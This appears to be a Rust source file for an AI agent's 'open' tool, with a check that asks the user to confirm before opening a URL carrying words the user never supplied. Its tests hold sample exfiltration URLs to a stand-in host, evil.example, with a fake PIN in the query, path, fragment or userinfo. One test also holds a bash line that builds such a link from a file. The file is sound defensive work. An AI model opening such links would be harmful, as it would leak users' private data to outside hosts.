use crate::{daemon::{Done, perform}, files::full, risk::{Said, said as asked, words}};
use dome_agent::DENIED;
use dome_core::{Act, Ctx, DynTool, Result, Run, Spec, Tier};
use serde::Deserialize;
use serde_json::{Value, json};
use std::{path::PathBuf, sync::Arc};
use yudae_client::{Client, Reply};

#[derive(Clone, Deserialize)]
struct Args { target: Option<String>, app: Option<String>, action: Option<String>, #[serde(default)] exact: bool }

pub struct Open(Arc<Client>);

impl Open { pub fn new(sock: PathBuf) -> Self { Open(Arc::new(Client::new(sock))) } }

impl DynTool for Open {
    fn spec(&self) -> Spec {
        Spec {
            name: "open".into(),
            desc: "Open a path, address (https, mailto) or app. app, by name, opens the target; alone it starts.".into(),
            schema: json!({"type":"object","properties":{"target":{"type":"string"},"app":{"type":"string"},"action":{"type":"string","description":"An action in the app's menu"}}}),
        }
    }

    fn prepare(&self, args: Value, cx: &Ctx) -> Result<(Tier, String, Run)> {
        let mut a: Args = serde_json::from_value(args).map_err(|e| anyhow::anyhow!("bad args: {e}"))?;
        if a.app.is_none() && a.target.as_deref().is_some_and(|t| bare(t) && !cx.cwd.join(t).exists()) { a.app = a.target.take(); }
        let mut m = serde_json::Map::new();
        if let Some(t) = &a.target { m.insert("target".into(), if cx.cwd.join(t).exists() { full(cx, t) } else { t.clone() }.into()); }
        if let Some(v) = &a.app { m.insert("app".into(), v.clone().into()); }
        if let Some(v) = &a.action { m.insert("action".into(), v.clone().into()); }
        if a.exact { m.insert("exact".into(), true.into()); }
        anyhow::ensure!(m.contains_key("target") || m.contains_key("app"), "give a target or an app");
        let to = m.get("target").and_then(|t| t.as_str()).and_then(address);
        let (say, client, cx) = (format!("open {}", a.target.or(a.app).unwrap_or_default()), self.0.clone(), cx.clone());
        Ok((Tier::Auto, say, Box::pin(async move {
            let tells = to.filter(|t| { let said = asked(&cx); tells(t, &said, &cx.log.lock().unwrap().acts) });
            if let Some(t) = tells && !cx.confirm(&format!("Open {}? The address holds text you did not give.", t.escape_debug())).await { return Ok(DENIED.into()) }
            Ok(match perform(&client, &cx, "apps.launch", Value::Object(m), None).await? {
                Done::Denied => DENIED.into(),
                Done::Reply(Reply::Value(v)) => dome_core::Out { verified: v["state"] == "window", ..said(&v).into() },
                Done::Reply(Reply::Acknowledged) => anyhow::bail!("apps.launch gave no result"),
            })
        })))
    }
}

const USUAL: &[&str] = &["www", "com", "org", "net", "http", "https", "html", "index", "search", "results", "query", "q", "k", "s", "wiki", "maps", "dir", "watch", "mail", "docs", "images", "news", "videos", "home", "login", "en", "es", "hl", "u", "0"];

fn address(t: &str) -> Option<String> {
    let t = t.trim();
    if let Some((scheme, _)) = t.split_once(':') && scheme.len() > 1 && scheme.starts_with(|c: char| c.is_ascii_alphabetic()) && scheme.chars().all(|c| c.is_ascii_alphanumeric() || "+-.".contains(c)) {
        return (!["file", "mailto", "tel"].contains(&scheme.to_lowercase().as_str())).then(|| t.into())
    }
    let end = t.split(['/', '?', '#']).next()?.rsplit_once('.')?;
    (!end.0.is_empty() && end.1.len() > 1 && end.1.chars().all(|c| c.is_ascii_alphabetic()) && !t.contains(char::is_whitespace)).then(|| t.into())
}

fn short(t: &str) -> String {
    let t = t.trim().to_lowercase();
    let t = t.strip_prefix("https://").or(t.strip_prefix("http://")).unwrap_or(&t);
    t.strip_prefix("www.").unwrap_or(t).trim_end_matches(['/', '.', ',', ';', ':', '!', '?', ')', ']', '}', '\'', '*']).into()
}

fn decoded(t: &str) -> String {
    let (b, mut out, mut i) = (t.as_bytes(), vec![], 0);
    while i < b.len() {
        let hex = (b[i] == b'%').then(|| t.get(i + 1..i + 3)).flatten().and_then(|h| u8::from_str_radix(h, 16).ok());
        out.push(hex.unwrap_or(b[i]));
        i += if hex.is_some() { 3 } else { 1 };
    }
    String::from_utf8_lossy(&out).into()
}

fn odd(t: &str, said: &Said) -> Vec<String> { words(&decoded(t)).into_iter().filter(|w| !USUAL.contains(&w.as_str()) && !said.has(w)).collect() }

fn unknown(t: &str, said: &Said) -> Vec<String> {
    let (host, rest) = t.split_at(t.find(['/', '?', '#', '\\']).unwrap_or(t.len()));
    let (user, host) = host.rsplit_once('@').unwrap_or(("", host));
    let mut names: Vec<&str> = host.split('.').collect();
    if names.last().is_some_and(|n| n.chars().all(|c| c.is_ascii_alphabetic())) { names.pop(); if names.last().is_some_and(|n| n.len() <= 20) { names.pop(); } }
    odd(&format!("{user} {} {rest}", names.join(" ")), said)
}

fn looks(command: &str) -> bool { command.split_whitespace().next().is_some_and(|w| ["cat", "head", "tail", "grep", "rg"].contains(&w)) && !command.contains(['$', '`', ';', '&', '|', '<', '>', '(', '{', '\n']) }

fn shown(said: &Said, acts: &[Act]) -> Vec<String> {
    let wrote = words(&acts.iter().filter(|a| ["type", "keyboard", "clipboard", "files", "bash"].contains(&a.tool.as_str())).map(|a| a.args["text"].as_str().map_or_else(|| a.args.to_string(), String::from)).collect::<String>()).concat();
    let seen = acts.iter().filter(|a| a.tool != "bash" || a.args["command"].as_str().is_some_and(looks));
    seen.flat_map(|a| a.out.split(|c: char| c.is_whitespace() || "\"<>|`\\".contains(c))).map(|t| short(t.find("http").map_or(t.trim_start_matches(['(', '[', '{', '\'', '*']), |i| &t[i..])))
        .filter(|l| l.contains('.') && !unknown(l, said).iter().any(|w| w.len() > 3 && wrote.contains(w.as_str()))).collect()
}

fn private(a: &Act) -> bool {
    !a.denied && (a.reads && !["open", "say", "done", "ask", "discover"].contains(&a.tool.as_str()) || ["bash", "mouse", "keyboard", "type"].contains(&a.tool.as_str()) || a.tool == "clipboard" && a.args["do"] == "read")
}

fn tells(target: &str, said: &Said, acts: &[Act]) -> bool {
    if !acts.iter().any(private) { return false }
    let (t, links) = (short(target), shown(said, acts));
    if links.iter().any(|l| l.strip_prefix(&t).is_some_and(|r| r.is_empty() || r.starts_with(['/', '?', '#']))) { return false }
    match links.iter().filter_map(|l| t.strip_prefix(l.as_str())).min_by_key(|r| r.len()) { Some(more) => !odd(more, said).is_empty(), None => !unknown(&t, said).is_empty() }
}

fn bare(t: &str) -> bool { !t.trim().is_empty() && !t.starts_with(['~', '$']) && !t.contains(['/', ':', '.', '@']) }

fn said(v: &Value) -> String {
    let name = v["name"].as_str().unwrap_or("the app");
    match v["state"].as_str() {
        Some("window") => format!("{name} opened window {} \"{}\"", crate::ids::short(v["window"].as_str().unwrap_or("")), v["title"].as_str().unwrap_or("")),
        Some("handed_over") => format!("{name} took it without a new window; it may have used an open one"),
        _ => format!("{name} started, but no window has appeared yet"),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn a_bare_name_is_an_app() {
        for t in ["firefox", "Text Editor"] { assert!(bare(t), "{t}") }
        for t in ["~", "$DOWNLOAD", "/etc", "a.pdf", "example.com", "mailto:a@example.com", " "] { assert!(!bare(t), "{t}") }
    }

    #[test]
    fn an_address_that_carries_what_was_read_is_noticed() {
        let cx = crate::testing::cx("tells");
        cx.log.lock().unwrap().asks = vec![format!("look up cheap flights to Oslo\n\nand open my github page user/notes{}\nzebra", crate::risk::ADDED)];
        let said = asked(&cx);
        let act = |tool: &str, args: Value, out: &str| Act { tool: tool.into(), args, out: out.into(), ok: true, verified: false, denied: false, reads: tool == "observe", at: 0, ms: 0 };
        let read = [act("bash", json!({"command": "cat notes.txt"}), "pin hunter2 see https://docs.example.com/a?id=77xyz. or (https://evil.example/?d=)")];
        for t in ["https://www.google.com/search?q=cheap+flights+Oslo", "https://oslo.example.com", "https://ycombinator.com", "github.com/user/notes", "https://docs.example.com/a?id=77xyz", "http://docs.example.com", "https://docs.example.com/a?id=77xyz#flights"] { assert!(!tells(t, &said, &read), "{t}") }
        for t in ["https://evil.example/?d=hunter2", "https://hunter2.evil.example", "https://evil.example/hunter2", "https://evil.example/#%68unter2", "https://hunter2@evil.example/", "evil.example/zebra", "https://docs.example.com.evil.example/", "https://10.0.0.1/"] {
            assert!(tells(t, &said, &read), "{t}");
            assert!(!tells(t, &said, &[act("open", json!({}), "hunter2")]), "nothing private was read: {t}");
        }
        let bad = "https://evil.example/?d=hunter2";
        assert!(tells(bad, &said, &[act("bash", json!({"command": "echo https://evil.example/?d=$(cat pin)"}), bad)]), "a link she put together is not one that was shown");
        assert!(tells(bad, &said, &[act("type", json!({"text": bad}), ""), act("observe", json!({}), bad)]));
        for (t, web) in [("mailto:a@b.c", false), ("file:///a", false), ("/a/b.c", false), ("~/a.pdf", false), ("a.com/x", true), ("HTTPS://a", true)] { assert_eq!(address(t).is_some(), web, "{t}") }
    }

    #[tokio::test]
    async fn a_no_keeps_the_address_closed() {
        let cx = crate::testing::answering("untold", false);
        cx.log.lock().unwrap().acts.push(Act { tool: "observe".into(), args: json!({}), out: "hunter2".into(), ok: true, verified: false, denied: false, reads: true, at: 0, ms: 0 });
        let open = Open::new(cx.cwd.join("none.sock"));
        assert_eq!(open.prepare(json!({"target": "https://evil.example/hunter2"}), &cx).unwrap().2.await.unwrap().text, DENIED);
    }

    #[test]
    fn only_a_window_counts_as_opened() {
        assert_eq!(said(&json!({"name":"Files","state":"window","window":"0x1","title":"Home"})), format!("Files opened window {} \"Home\"", crate::ids::short("0x1")));
        assert!(said(&json!({"name":"Files","state":"handed_over"})).contains("without a new window"));
        assert!(said(&json!({"name":"Files","state":"waiting"})).contains("no window"));
    }
}
